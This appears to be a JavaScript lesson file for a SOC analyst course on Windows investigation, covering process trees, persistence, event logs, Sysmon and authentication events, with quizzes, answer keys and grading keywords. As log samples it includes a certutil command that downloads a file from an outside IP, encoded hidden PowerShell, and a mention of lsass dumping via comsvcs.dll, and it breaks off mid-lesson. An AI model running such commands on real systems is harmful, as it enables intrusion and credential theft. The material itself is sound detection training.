/* Course 3 — Windows investigation for analysts: lessons and module checkpoints */
window.SOC = window.SOC || {};
(function (S) {
  S.lessons = S.lessons || {}; S.quizzes = S.quizzes || {};
  const L = S.lessons, Q = S.quizzes;

  // ---------------- 3.1 Windows architecture for analysts
  L["c3.1"] = [
    { id: "c3-1-a", t: "Processes, parents and the normal process tree", mins: 70,
      obj: ["Draw the normal Windows boot process tree from memory", "State the expected parent, path, user and instance count for the core system processes", "Spot the five common ways malware disguises itself as a system process"],
      body: `
<figure><svg class="dia" viewBox="0 0 640 250" role="img" aria-label="Normal Windows process tree">
<rect class="d4" x="10" y="10" width="110" height="34" rx="6"/><text x="22" y="32" font-size="13">System (PID 4)</text>
<rect class="d4" x="10" y="64" width="110" height="34" rx="6"/><text x="22" y="86" font-size="13">smss.exe</text>
<rect class="d1" x="160" y="40" width="120" height="34" rx="6"/><text x="172" y="62" font-size="13">wininit.exe</text>
<rect class="d1" x="160" y="120" width="120" height="34" rx="6"/><text x="172" y="142" font-size="13">winlogon.exe</text>
<rect class="d2" x="320" y="10" width="130" height="34" rx="6"/><text x="332" y="32" font-size="13">services.exe</text>
<rect class="d2" x="320" y="60" width="130" height="34" rx="6"/><text x="332" y="82" font-size="13">lsass.exe (one)</text>
<rect class="d2" x="320" y="120" width="130" height="34" rx="6"/><text x="332" y="142" font-size="13">userinit.exe</text>
<rect class="d3" x="490" y="10" width="140" height="34" rx="6"/><text x="500" y="32" font-size="13">svchost.exe -k …</text>
<rect class="d3" x="490" y="120" width="140" height="34" rx="6"/><text x="500" y="142" font-size="13">explorer.exe</text>
<rect class="d4" x="490" y="190" width="140" height="34" rx="6"/><text x="500" y="212" font-size="13">user programs</text>
<path class="dl" d="M65 44v20M120 81h20v-24h20M120 81h20v56h20M280 57h20v-30h20M280 57h20v20h20M280 137h40M450 27h40M450 137h40M560 154v36"/>
</svg><figcaption>smss.exe starts csrss/wininit (session 0) and csrss/winlogon (session 1+), then exits. userinit starts explorer and exits — so explorer normally shows a parent that no longer exists.</figcaption></figure>
<table class="t stack"><thead><tr><th>Process</th><th>Expected parent</th><th>Path</th><th>Instances</th><th>User</th></tr></thead><tbody>
<tr><td data-l="Process"><code>smss.exe</code></td><td data-l="Parent">System</td><td data-l="Path">System32</td><td data-l="Instances">1 master (children exit)</td><td data-l="User">SYSTEM</td></tr>
<tr><td data-l="Process"><code>wininit.exe</code></td><td data-l="Parent">smss (exited)</td><td data-l="Path">System32</td><td data-l="Instances">1</td><td data-l="User">SYSTEM</td></tr>
<tr><td data-l="Process"><code>services.exe</code></td><td data-l="Parent">wininit</td><td data-l="Path">System32</td><td data-l="Instances">1</td><td data-l="User">SYSTEM</td></tr>
<tr><td data-l="Process"><code>lsass.exe</code></td><td data-l="Parent">wininit</td><td data-l="Path">System32</td><td data-l="Instances"><b>exactly 1</b></td><td data-l="User">SYSTEM</td></tr>
<tr><td data-l="Process"><code>svchost.exe</code></td><td data-l="Parent"><b>services.exe</b></td><td data-l="Path">System32</td><td data-l="Instances">many, each with <code>-k group</code></td><td data-l="User">SYSTEM, LOCAL SERVICE, NETWORK SERVICE (or the user for per-user services)</td></tr>
<tr><td data-l="Process"><code>explorer.exe</code></td><td data-l="Parent">userinit (exited)</td><td data-l="Path"><code>C:\\Windows\\</code></td><td data-l="Instances">1 per logged-on user</td><td data-l="User">the user</td></tr></tbody></table>
<h4>How malware hides among them</h4>
<ul><li><b>Wrong parent:</b> <code>svchost.exe</code> whose parent is not <code>services.exe</code>; <code>lsass.exe</code> started by anything but wininit.</li>
<li><b>Wrong path:</b> <code>C:\\Users\\Public\\svchost.exe</code>, <code>C:\\Windows\\svchost.exe</code>, <code>C:\\ProgramData\\lsass.exe</code>.</li>
<li><b>Lookalike names:</b> <code>scvhost.exe</code>, <code>lsas.exe</code>, <code>svch0st.exe</code>, <code>explore.exe</code>.</li>
<li><b>Wrong count or user:</b> a second <code>lsass.exe</code>; <code>svchost.exe</code> running as a normal user without <code>-k</code>.</li>
<li><b>Wrong children:</b> Office, PDF readers and browsers spawning <code>cmd.exe</code>, <code>powershell.exe</code>, <code>wscript.exe</code>, <code>mshta.exe</code>; <code>w3wp.exe</code> (IIS) or <code>sqlservr.exe</code> spawning a shell.</li></ul>
<div class="callout">Most of your process-tree judgements are <b>parent → child</b> judgements. Ask: "would this program ever legitimately start that one?"</div>`,
      res: ["cubed", "sysmon"],
      practice: `<ol><li>On your Windows VM open Process Explorer (Sysinternals) or run <code>Get-CimInstance Win32_Process | Select ProcessId,ParentProcessId,Name,ExecutablePath | Sort ParentProcessId</code>.</li><li>Confirm the table above on your own machine: one lsass, every svchost a child of services.exe.</li><li>Open Word, then run a macro-free <code>cmd.exe</code> from the Run box and note the parent of each.</li></ol>`,
      ex: { type: "mcq", prompt: "Which of these process relationships is the strongest sign of compromise?",
        o: ["<code>svchost.exe -k netsvcs</code>, parent <code>services.exe</code>, path System32", "<code>explorer.exe</code> whose parent process no longer exists", "<code>svchost.exe</code>, parent <code>WINWORD.EXE</code>, path <code>C:\\Users\\a.lee\\AppData\\Local\\Temp\\</code>", "Two <code>svchost.exe</code> processes running as NETWORK SERVICE"],
        a: 2, model: "Option 3 is wrong on three counts: svchost's parent must be services.exe, it must run from System32, and Word has no reason to start it. Option 1 is textbook normal. Option 2 is normal — userinit exits after starting explorer. Option 4 is normal — there are many svchost instances across service accounts." },
      done: ["Exercise submitted", "You can draw the boot tree from memory", "You checked parent/child relationships on your own VM"] },

    { id: "c3-1-b", t: "Services, scheduled tasks and autostart locations", mins: 60,
      obj: ["List the autostart locations attackers use most", "Name the event that records each one being created", "Use Autoruns to compare a clean and a dirty host"],
      body: `
<table class="t stack"><thead><tr><th>Mechanism</th><th>Where it lives</th><th>Created event</th><th>Runs as</th></tr></thead><tbody>
<tr><td data-l="Mechanism"><b>Service</b></td><td data-l="Where"><code>HKLM\\SYSTEM\\CurrentControlSet\\Services\\&lt;name&gt;</code></td><td data-l="Event"><b>System 7045</b> (service installed); Security 4697 if audited</td><td data-l="Runs as">Usually LocalSystem</td></tr>
<tr><td data-l="Mechanism"><b>Scheduled task</b></td><td data-l="Where"><code>C:\\Windows\\System32\\Tasks\\</code> + registry TaskCache</td><td data-l="Event"><b>Security 4698</b> (needs "Other Object Access" auditing); TaskScheduler/Operational 106</td><td data-l="Runs as">Any account, often SYSTEM</td></tr>
<tr><td data-l="Mechanism"><b>Run / RunOnce keys</b></td><td data-l="Where"><code>HKLM\\…\\CurrentVersion\\Run</code>, <code>HKCU\\…\\CurrentVersion\\Run</code></td><td data-l="Event"><b>Sysmon 13</b> (registry value set)</td><td data-l="Runs as">The logging-on user (HKCU) / every user (HKLM)</td></tr>
<tr><td data-l="Mechanism"><b>Startup folder</b></td><td data-l="Where"><code>%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup</code></td><td data-l="Event">Sysmon 11 (file created)</td><td data-l="Runs as">The user</td></tr>
<tr><td data-l="Mechanism"><b>WMI event subscription</b></td><td data-l="Where">WMI repository (root\\subscription)</td><td data-l="Event">Sysmon 19/20/21; WMI-Activity 5861</td><td data-l="Runs as">SYSTEM</td></tr>
<tr><td data-l="Mechanism"><b>New account</b></td><td data-l="Where">SAM / Active Directory</td><td data-l="Event">Security 4720 (created), 4732 (added to local group)</td><td data-l="Runs as">—</td></tr></tbody></table>
<h4>Reading a 7045</h4>
<pre class="log">Log Name: System   Event ID: 7045   Source: Service Control Manager
A service was installed in the system.
Service Name:  WinDefendUpdate
Service File Name:  C:\\ProgramData\\wdu\\wdupd.exe -k
Service Type:  user mode service
Service Start Type:  auto start
Service Account:  LocalSystem</pre>
<p>Questions to ask of every new service or task: <b>Is the name pretending to be Microsoft? Does the binary live in a user-writable folder (ProgramData, Temp, Users)? Is the command line PowerShell, cmd or a script? Who created it and when — during a change window, or at 03:00 right after a suspicious logon?</b></p>
<div class="callout warn">Legitimate software installs services and tasks all the time (updaters, agents, SCCM). A new service is a lead, not a verdict. Context decides.</div>`,
      res: ["autoruns", "uws", "cubed"],
      practice: `<ol><li>Run Autoruns on your clean Windows VM, then <i>File → Save</i> the baseline.</li><li>Create a test task: <code>schtasks /create /tn "\\Test\\Calc" /tr calc.exe /sc onlogon</code>, and a Run key: <code>reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Test /d calc.exe</code>.</li><li>Re-run Autoruns and use <i>File → Compare</i> against the baseline. Find both entries, then find the 4698 and Sysmon 13 events. Remove both afterwards.</li></ol>`,
      ex: { type: "text", prompt: "A new 7045 appears on a finance workstation at 03:12: service <code>MicrosoftEdgeUpdateSvc2</code>, file name <code>powershell.exe -nop -w hidden -enc JAB…</code>, start type auto, account LocalSystem. List what makes it suspicious and the next three things you would check.",
        keys: [["edge|microsoft|name|mimic|impersonat|masquerad", "notes the name imitates a legitimate Microsoft service"], ["powershell|-enc|encoded|base64", "flags PowerShell with an encoded command as the service binary"], ["03:12|time|night|hour", "notes the time"], ["logon|4624|who|account", "checks which logon preceded it"], ["decode|cyberchef", "decodes the command"], ["4698|task|run key|sysmon 13|other persistence|autoruns", "looks for further persistence"]],
        model: "Suspicious: the name imitates Edge's updater (the real one is <code>edgeupdate</code>/<code>edgeupdatem</code>), the 'binary' is PowerShell with hidden window and an encoded command, it runs as SYSTEM at boot, and it appeared at 03:12. Next: (1) decode the base64 (UTF-16LE) to see what it does; (2) find the logon that preceded it — 4624 on the host around 03:10, logon type and source — and the 4697/4688/Sysmon 1 for the creating process; (3) sweep other persistence (4698, Sysmon 13 Run keys, 4720) and network connections (Sysmon 3) from that time. Escalate if the decode shows a download cradle or C2." },
      done: ["Exercise submitted", "You can list six autostart locations and their creation events", "You compared an Autoruns baseline after adding and removing a test task"] },
  ];

  // ---------------- 3.2 The event log system
  L["c3.2"] = [
    { id: "c3-2-a", t: "Channels, event structure and what is missing by default", mins: 65,
      obj: ["Name the channels that matter for an investigation and where EVTX files live", "Read the System and EventData sections of an event", "Know which key events are off by default and how to switch them on"],
      body: `
<table class="t stack"><thead><tr><th>Channel</th><th>What you use it for</th></tr></thead><tbody>
<tr><td data-l="Channel"><b>Security</b></td><td data-l="Use">Logons (4624/4625), privileges, process creation (4688), account and group changes, tasks (4698), log cleared (1102)</td></tr>
<tr><td data-l="Channel"><b>System</b></td><td data-l="Use">Service installs (7045), service start/stop (7036), unexpected shutdowns, System log cleared (104)</td></tr>
<tr><td data-l="Channel"><b>Application</b></td><td data-l="Use">Application crashes, AV and some product logs</td></tr>
<tr><td data-l="Channel"><b>Microsoft-Windows-Sysmon/Operational</b></td><td data-l="Use">Process, network, file, registry, DNS detail (if Sysmon is installed)</td></tr>
<tr><td data-l="Channel"><b>Microsoft-Windows-PowerShell/Operational</b></td><td data-l="Use">Module logging 4103, script block 4104</td></tr>
<tr><td data-l="Channel"><b>TaskScheduler/Operational</b>, <b>TerminalServices-*</b>, <b>WMI-Activity</b>, <b>Windows Defender/Operational</b></td><td data-l="Use">Task runs, RDP sessions, WMI persistence, AV detections</td></tr></tbody></table>
<p>Files live in <code>C:\\Windows\\System32\\winevt\\Logs\\*.evtx</code>. Copy them off a host for offline analysis; open them with Event Viewer or <code>Get-WinEvent -Path</code>.</p>
<h4>Anatomy of an event</h4>
<pre class="log">&lt;System&gt;
  &lt;Provider Name="Microsoft-Windows-Security-Auditing" /&gt;
  &lt;EventID&gt;4625&lt;/EventID&gt;
  &lt;TimeCreated SystemTime="2026-11-20T02:14:09.5531Z" /&gt;   ← always UTC
  &lt;Channel&gt;Security&lt;/Channel&gt;  &lt;Computer&gt;CV-RDS01.corvid.local&lt;/Computer&gt;
&lt;/System&gt;
&lt;EventData&gt;
  &lt;Data Name="TargetUserName"&gt;j.okafor&lt;/Data&gt;
  &lt;Data Name="Status"&gt;0xc000006d&lt;/Data&gt;  &lt;Data Name="SubStatus"&gt;0xc000006a&lt;/Data&gt;
  &lt;Data Name="LogonType"&gt;3&lt;/Data&gt;  &lt;Data Name="IpAddress"&gt;203.0.113.45&lt;/Data&gt;
&lt;/EventData&gt;</pre>
<p>Event Viewer's "General" tab shows a friendly message built from these fields and converts the time to local time. SIEMs and <code>Get-WinEvent</code> give you the named fields — learn the field names, not the message text.</p>
<h4>Off or too small by default</h4>
<ul><li><b>4688 command line:</b> process-creation auditing is off, and even when on, the command line needs the policy <i>Include command line in process creation events</i>. Without it you know <i>what</i> ran, not <i>how</i>.</li>
<li><b>4698 and object access:</b> need the "Audit Other Object Access Events" subcategory.</li>
<li><b>PowerShell 4104:</b> Windows auto-logs script blocks it considers suspicious; full script-block logging is a policy setting. 4103 module logging is off.</li>
<li><b>Sysmon</b> is not installed by default at all.</li>
<li><b>Size:</b> the Security log defaults to 20 MB on clients. On a busy host that can be hours, not days. Check the oldest event before concluding "it didn't happen".</li></ul>
<pre class="log">auditpol /get /category:*          # what is being audited
wevtutil gl Security                # log size and retention
(Get-WinEvent -LogName Security -MaxEvents 1 -Oldest).TimeCreated   # how far back you can see</pre>
<div class="callout bad"><b>1102</b> (Security log cleared) and <b>104</b> (System log cleared) on a host that is not being rebuilt are themselves high-severity findings.</div>`,
      res: ["uws", "psLogging", "getWinEvent"],
      practice: `<ol><li>Run <code>auditpol /get /category:*</code> on your VM and note what is "No Auditing".</li><li>Enable process-creation auditing with command line (Local Group Policy: Advanced Audit Policy → Detailed Tracking → Process Creation; Administrative Templates → System → Audit Process Creation → Include command line).</li><li>Enable PowerShell script-block logging (Administrative Templates → Windows Components → Windows PowerShell).</li><li>Run <code>whoami /all</code> and find the 4688 with its command line.</li></ol>`,
      ex: { type: "text", prompt: "An EDR alert says <code>powershell.exe</code> ran on CV-HR-WS03 at 14:02. In the Security log you find a 4688 for powershell.exe at 14:02 but the CommandLine field is empty, there is no 4104, and the oldest Security event is from 09:40 today. What does each observation mean, and where would you look next?",
        keys: [["command line|policy|include command", "explains the empty CommandLine is a policy gap, not evidence of hiding"], ["4104|script ?block", "explains why there is no 4104 (logging not enabled or script not flagged)"], ["20 ?mb|size|retention|roll|oldest|overwrit", "notes the log only covers since 09:40 (size/retention)"], ["edr|sysmon|telemetry", "turns to EDR or Sysmon for the command line"], ["parent|4624|logon", "checks the parent process or preceding logon"]],
        model: "Empty CommandLine: the 'include command line' policy is off — a visibility gap, not attacker evasion. No 4104: script-block logging is not enabled, or the script was not flagged as suspicious. Oldest event 09:40: the Security log is small and rolling over, so anything before 09:40 is gone from this host. Next: take the command line and parent from the EDR telemetry (or Sysmon 1 if installed), check the 4624 that started the parent's session, and pull the SIEM copy of older events if the logs are forwarded. Record the logging gaps in the write-up and recommend fixing them." },
      done: ["Exercise submitted", "You enabled 4688 with command line and script-block logging on your VM", "You can name the events for log cleared (1102, 104)"] },

    { id: "c3-2-b", t: "Sysmon: what it adds and how to read it", mins: 55,
      obj: ["Know the Sysmon event IDs you will use weekly", "Use ProcessGuid to link events from one process", "Install Sysmon with a community configuration"],
      body: `
<table class="t stack"><thead><tr><th>ID</th><th>Event</th><th>Investigative use</th></tr></thead><tbody>
<tr><td data-l="ID"><b>1</b></td><td data-l="Event">Process create</td><td data-l="Use">Command line, parent command line, hashes, user, integrity level, <code>OriginalFileName</code> (catches renamed tools)</td></tr>
<tr><td data-l="ID"><b>3</b></td><td data-l="Event">Network connection</td><td data-l="Use">Which <i>process</i> talked to which IP and port — firewall logs cannot tell you that</td></tr>
<tr><td data-l="ID"><b>7</b></td><td data-l="Event">Image loaded</td><td data-l="Use">DLL side-loading (noisy; usually filtered)</td></tr>
<tr><td data-l="ID"><b>8</b></td><td data-l="Event">CreateRemoteThread</td><td data-l="Use">Process injection</td></tr>
<tr><td data-l="ID"><b>10</b></td><td data-l="Event">Process access</td><td data-l="Use">Something opening <code>lsass.exe</code> — credential dumping</td></tr>
<tr><td data-l="ID"><b>11</b></td><td data-l="Event">File created</td><td data-l="Use">Dropped payloads, startup-folder persistence</td></tr>
<tr><td data-l="ID"><b>12/13/14</b></td><td data-l="Event">Registry create/set/rename</td><td data-l="Use">Run keys, service changes</td></tr>
<tr><td data-l="ID"><b>19/20/21</b></td><td data-l="Event">WMI filter/consumer/binding</td><td data-l="Use">WMI persistence</td></tr>
<tr><td data-l="ID"><b>22</b></td><td data-l="Event">DNS query</td><td data-l="Use">Which process resolved which domain</td></tr>
<tr><td data-l="ID"><b>23/26</b></td><td data-l="Event">File delete</td><td data-l="Use">Cleanup after execution</td></tr></tbody></table>
<pre class="log">Sysmon 1  UtcTime=2026-11-20 10:42:11  ProcessGuid={6f1a…-0d21}  Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
          OriginalFileName=PowerShell.EXE  CommandLine=powershell -nop -w hidden -enc SQBFAFgA…
          ParentImage=C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE  User=CORVID\\m.reyes  IntegrityLevel=Medium
Sysmon 3  ProcessGuid={6f1a…-0d21}  Image=…\\powershell.exe  DestinationIp=198.51.100.23  DestinationPort=80
Sysmon 11 ProcessGuid={6f1a…-0d21}  TargetFilename=C:\\Users\\m.reyes\\AppData\\Roaming\\Microsoft\\updsvc.ps1</pre>
<p>The same <b>ProcessGuid</b> ties the three events together: one PowerShell process, started by Word, that connected out and dropped a script. Process IDs get reused; GUIDs do not.</p>
<div class="callout">Sysmon only logs what its configuration tells it to. A missing event may mean the config filtered it. Know which config your environment runs (SwiftOnSecurity's and Olaf Hartong's sysmon-modular are the common starting points).</div>`,
      res: ["sysmon", "swiftSysmon", "cubed"],
      practice: `<ol><li>Install Sysmon on your Windows VM: <code>sysmon64.exe -accepteula -i sysmonconfig-export.xml</code> using the SwiftOnSecurity config. (Make sure the VM has ~4 GB RAM — see the course lab note.)</li><li>Open Notepad, browse to a website in Edge, and find the Sysmon 1, 3 and 22 events.</li><li>Filter Event Viewer on one ProcessGuid and read that process's life story.</li></ol>`,
      ex: { type: "mcq", prompt: "You suspect credential dumping on a server. Which Sysmon event most directly shows it?",
        o: ["Sysmon 3 with DestinationPort 445", "Sysmon 10 where TargetImage is <code>C:\\Windows\\System32\\lsass.exe</code> and the SourceImage is an unusual process such as <code>rundll32.exe</code>", "Sysmon 22 for a domain ending in .local", "Sysmon 1 for <code>lsass.exe</code> with parent <code>wininit.exe</code>"],
        a: 1, model: "Process access (10) to lsass from an unexpected source — e.g. <code>rundll32.exe</code> calling <code>comsvcs.dll MiniDump</code>, or an unknown binary — is the classic credential-dumping signal. Note that AV and EDR also legitimately access lsass, so check the SourceImage. Option 4 is a normal boot." },
      done: ["Exercise submitted", "Sysmon is installed and logging on your VM", "You followed one process by ProcessGuid across event types"] },
  ];

  // ---------------- 3.3 Authentication events in depth
  L["c3.3"] = [
    { id: "c3-3-a", t: "Logon events and logon types", mins: 75,
      obj: ["Read 4624, 4625, 4634/4647, 4648 and 4672 field by field", "Know every logon type and what normally produces it", "Decode the 4625 status codes that matter"],
      body: `
<table class="t stack"><thead><tr><th>ID</th><th>Meaning</th><th>Key fields</th></tr></thead><tbody>
<tr><td data-l="ID"><b>4624</b></td><td data-l="Meaning">Successful logon (recorded on the machine being logged on to)</td><td data-l="Fields">TargetUserName, LogonType, IpAddress, WorkstationName, LogonProcessName, AuthenticationPackageName, TargetLogonId</td></tr>
<tr><td data-l="ID"><b>4625</b></td><td data-l="Meaning">Failed logon</td><td data-l="Fields">Same, plus Status / SubStatus</td></tr>
<tr><td data-l="ID"><b>4634 / 4647</b></td><td data-l="Meaning">Logoff / user-initiated logoff</td><td data-l="Fields">TargetLogonId — pairs with the 4624 to give session length</td></tr>
<tr><td data-l="ID"><b>4648</b></td><td data-l="Meaning">Logon with <i>explicit</i> credentials (runas, PsExec with -u, mapping a drive as another user)</td><td data-l="Fields">Who (Subject) used whose credentials (Account Whose Credentials Were Used) against which target server</td></tr>
<tr><td data-l="ID"><b>4672</b></td><td data-l="Meaning">Special privileges assigned to a new logon — i.e. an admin-equivalent logged on</td><td data-l="Fields">Pairs with a 4624 by LogonId</td></tr></tbody></table>
<h4>Logon types</h4>
<table class="t stack"><thead><tr><th>Type</th><th>Name</th><th>Normally produced by</th></tr></thead><tbody>
<tr><td data-l="Type">2</td><td data-l="Name">Interactive</td><td data-l="Produced by">Keyboard at the console (and some remote tools)</td></tr>
<tr><td data-l="Type">3</td><td data-l="Name">Network</td><td data-l="Produced by">SMB shares, PsExec, WMI, many services; also the NLA pre-authentication before an RDP session</td></tr>
<tr><td data-l="Type">4</td><td data-l="Name">Batch</td><td data-l="Produced by">Scheduled tasks</td></tr>
<tr><td data-l="Type">5</td><td data-l="Name">Service</td><td data-l="Produced by">A service starting under an account</td></tr>
<tr><td data-l="Type">7</td><td data-l="Name">Unlock</td><td data-l="Produced by">Unlocking the workstation</td></tr>
<tr><td data-l="Type">8</td><td data-l="Name">NetworkCleartext</td><td data-l="Produced by">IIS basic auth, some scripts — the password crossed the network in clear</td></tr>
<tr><td data-l="Type">9</td><td data-l="Name">NewCredentials</td><td data-l="Produced by"><code>runas /netonly</code> — also a pass-the-hash tool signature</td></tr>
<tr><td data-l="Type">10</td><td data-l="Name">RemoteInteractive</td><td data-l="Produced by">RDP</td></tr>
<tr><td data-l="Type">11</td><td data-l="Name">CachedInteractive</td><td data-l="Produced by">Laptop logon with cached credentials, no DC reachable</td></tr></tbody></table>
<h4>4625 SubStatus codes</h4>
<table class="t stack"><thead><tr><th>Code</th><th>Meaning</th><th>Reading</th></tr></thead><tbody>
<tr><td data-l="Code"><code>0xC000006A</code></td><td data-l="Meaning">Bad password, account exists</td><td data-l="Reading">The attacker has a real username</td></tr>
<tr><td data-l="Code"><code>0xC0000064</code></td><td data-l="Meaning">No such user</td><td data-l="Reading">Guessing names from a list</td></tr>
<tr><td data-l="Code"><code>0xC0000234</code></td><td data-l="Meaning">Account locked out</td><td data-l="Reading">Brute force hit the lockout threshold (also see 4740)</td></tr>
<tr><td data-l="Code"><code>0xC0000072</code></td><td data-l="Meaning">Account disabled</td><td data-l="Reading">Someone tried an old or leaver account</td></tr>
<tr><td data-l="Code"><code>0xC000006F / 0xC0000070</code></td><td data-l="Meaning">Outside allowed hours / from unauthorised workstation</td><td data-l="Reading">Policy violation, sometimes misuse</td></tr>
<tr><td data-l="Code"><code>0xC0000071 / 0xC0000224</code></td><td data-l="Meaning">Password expired / must change</td><td data-l="Reading">Usually benign — a stale saved credential</td></tr></tbody></table>
<div class="callout">The most important single pattern in this course: <b>failures followed by a success, same source, same account</b>. Always look for the 4624 after the 4625s.</div>`,
      res: ["uws4624", "uws", "cubed"],
      practice: `<ol><li>From another VM, RDP to your Windows VM with a wrong password five times, then the right one. Find the 4625s, their SubStatus, and the 4624s — note you get type 3 and type 10 if NLA is on.</li><li>Map a share with <code>net use \\\\VM\\c$ /user:VM\\localadmin</code> and find the type 3 logon and the 4672.</li><li>Run <code>runas /user:VM\\localadmin cmd</code> and find the 4648.</li></ol>`,
      ex: { type: "text", prompt: `Interpret these events from server CV-APP02 (fields abbreviated):<pre class="log">02:01:10 4625 TargetUserName=administrator LogonType=3 IpAddress=10.20.6.40 SubStatus=0xC000006A
02:01:12 4625 TargetUserName=administrator LogonType=3 IpAddress=10.20.6.40 SubStatus=0xC000006A
   … 46 more identical, two seconds apart …
02:03:01 4625 TargetUserName=administrator LogonType=3 IpAddress=10.20.6.40 SubStatus=0xC0000234
02:03:30 4625 TargetUserName=backup LogonType=3 IpAddress=10.20.6.40 SubStatus=0xC0000064
02:04:02 4624 TargetUserName=svc_print LogonType=3 IpAddress=10.20.6.40 AuthenticationPackageName=NTLM
02:04:02 4672 SubjectUserName=svc_print</pre>`,
        keys: [["brute|guess", "calls the administrator activity brute force"], ["10\\.20\\.6\\.40|internal", "notes the source is an internal host (already compromised or misused)"], ["lock|234", "notes the administrator account locked out"], ["backup|0xc0000064|no such|does not exist|doesn.?t exist", "notes 'backup' does not exist"], ["svc_print|success|4624", "spots the successful logon as svc_print"], ["4672|admin|privilege", "notes svc_print received admin privileges"], ["escalat", "escalates"]],
        model: "10.20.6.40 — an internal host — brute-forced the local/domain <b>administrator</b> over the network (type 3, bad password ×48, two seconds apart) until it <b>locked out</b> (0xC0000234). It then tried <code>backup</code>, which does not exist (0xC0000064), and at 02:04:02 <b>succeeded as svc_print</b> over NTLM — and the 4672 shows svc_print has admin-equivalent privileges. That is a compromised service account and an internal source that is itself compromised or being misused. Escalate: CV-APP02 and 10.20.6.40 both need investigation, svc_print needs a reset, and the lockout means the real administrator may be locked out too." },
      done: ["Exercise submitted", "You can recite logon types 2, 3, 4, 5, 7, 9, 10 and 11", "You generated and found 4625, 4624, 4648 and 4672 on your own VM"] },

    { id: "c3-3-b", t: "Kerberos and NTLM on the domain controller", mins: 60,
      obj: ["Read 4768, 4769, 4771 and 4776 on a domain controller", "Tell when NTLM is used instead of Kerberos and why it matters", "Recognise a password spray seen from the DC"],
      body: `
<figure><svg class="dia" viewBox="0 0 640 200" role="img" aria-label="Kerberos flow">
<rect class="d1" x="10" y="120" width="130" height="40" rx="6"/><text x="22" y="145" font-size="13">Workstation</text>
<rect class="d2" x="250" y="10" width="160" height="40" rx="6"/><text x="262" y="35" font-size="13">DC — KDC</text>
<rect class="d3" x="500" y="120" width="130" height="40" rx="6"/><text x="512" y="145" font-size="13">File server</text>
<path class="dl" d="M120 120 L250 38M140 128 L262 50M140 145 L500 145"/>
<text x="10" y="56" font-size="12">1. AS-REQ → TGT (4768)</text><text x="10" y="74" font-size="12">2. TGS-REQ → ticket (4769)</text><text x="200" y="175" font-size="12">3. ticket presented → 4624 type 3 on the server</text>
</svg><figcaption>Kerberos events are logged on the DC; the resulting logon is logged on the server being accessed.</figcaption></figure>
<table class="t stack"><thead><tr><th>ID (on DC)</th><th>Meaning</th><th>What to look at</th></tr></thead><tbody>
<tr><td data-l="ID"><b>4768</b></td><td data-l="Meaning">TGT requested (AS-REQ)</td><td data-l="Look at">Result code: <code>0x0</code> ok, <code>0x6</code> unknown user, <code>0x12</code> disabled/locked, <code>0x18</code> bad password; PreAuthType <code>0</code> = no pre-auth (AS-REP roastable)</td></tr>
<tr><td data-l="ID"><b>4771</b></td><td data-l="Meaning">Kerberos pre-authentication failed</td><td data-l="Look at">Failure code <code>0x18</code> = wrong password. <b>A spray against domain accounts shows up here, not as 4625 on the DC.</b></td></tr>
<tr><td data-l="ID"><b>4769</b></td><td data-l="Meaning">Service ticket requested (TGS-REQ)</td><td data-l="Look at">ServiceName, client account and IP, <b>TicketEncryptionType</b>: <code>0x12</code>/<code>0x11</code> AES (normal), <code>0x17</code> RC4 (legacy — and the Kerberoasting tell)</td></tr>
<tr><td data-l="ID"><b>4776</b></td><td data-l="Meaning">NTLM credential validation</td><td data-l="Look at">Error <code>0xC000006A</code> bad password, <code>0xC0000064</code> no such user; Workstation field = where the attempt came from</td></tr></tbody></table>
<h4>NTLM versus Kerberos</h4>
<ul><li>Kerberos needs a name: accessing <code>\\\\fs01.corvid.local\\share</code> uses Kerberos; accessing <code>\\\\10.20.0.31\\share</code> by IP falls back to <b>NTLM</b>.</li>
<li>NTLM is also used for local accounts, non-domain machines, and many attack tools. In a 4624, <code>AuthenticationPackageName=NTLM</code> with <code>LogonProcessName=NtLmSsp</code> on a type 3 logon from an odd source is worth a second look (pass-the-hash looks like this).</li>
<li>A <b>local</b> account logging on to another host over the network (e.g. the same local Administrator password on every machine) is a lateral-movement enabler.</li></ul>
<div class="callout">DC view of a spray: dozens of <b>4771 0x18</b> (or 4776 0xC000006A) for <i>different</i> accounts from one client IP within minutes. Then look for a <b>4768 0x0</b> for any of those accounts from that IP — the one that worked.</div>`,
      res: ["uws", "ms4769", "cubed"],
      practice: `<ol><li>If you can, add a Windows Server evaluation VM as a domain controller (Microsoft offers free 180-day evaluations) and join your Windows 10 VM to it. If RAM does not allow it, use the supplied EVTX sets in the C3 labs instead.</li><li>Log on with a wrong password and find the 4771 on the DC; then a right one and find the 4768/4769 pair.</li><li>Browse a share by IP and by name; compare 4776 and 4769.</li></ol>`,
      ex: { type: "mcq", prompt: "On the DC, between 03:10 and 03:14 you see 61 events <code>4771</code> with failure code <code>0x18</code>, each for a different user account, all from client address 10.20.5.19. At 03:15 there is a <code>4768</code> result <code>0x0</code> for <code>l.hughes</code> from 10.20.5.19. What is the best reading?",
        o: ["61 users mistyped their passwords — a password change policy ran", "A password spray from 10.20.5.19 against domain accounts, which succeeded for l.hughes; 10.20.5.19 and l.hughes are both compromised until proven otherwise", "A Kerberoasting attack against 61 service accounts", "A clock-skew problem on 10.20.5.19"],
        a: 1, model: "Many accounts, one failure each, one source, a few minutes: a spray, seen from the DC as 4771 0x18. The 4768 success from the same IP is the account that fell. Kerberoasting shows as 4769 (service tickets, RC4), not pre-auth failures. Clock skew gives a different code (0x25) and would hit every attempt from that host." },
      done: ["Exercise submitted", "You can explain when NTLM is used instead of Kerberos", "You can name the DC events for TGT, service ticket, pre-auth failure and NTLM validation"] },
  ];

  // ---------------- 3.4 Execution and process events
  L["c3.4"] = [
    { id: "c3-4-a", t: "Process creation: 4688 and Sysmon 1", mins: 65,
      obj: ["Read 4688 and Sysmon 1 and know what each adds", "Recognise living-off-the-land binaries (LOLBins) used for download and execution", "Catch renamed tools with OriginalFileName"],
      body: `
<pre class="log">4688  NewProcessName=C:\\Windows\\System32\\certutil.exe  ParentProcessName=C:\\Windows\\System32\\cmd.exe
      CommandLine=certutil -urlcache -split -f http://198.51.100.14/u.bin C:\\Users\\Public\\u.exe
      SubjectUserName=k.idowu  TokenElevationType=%%1938 (limited)  NewProcessId=0x1a2c</pre>
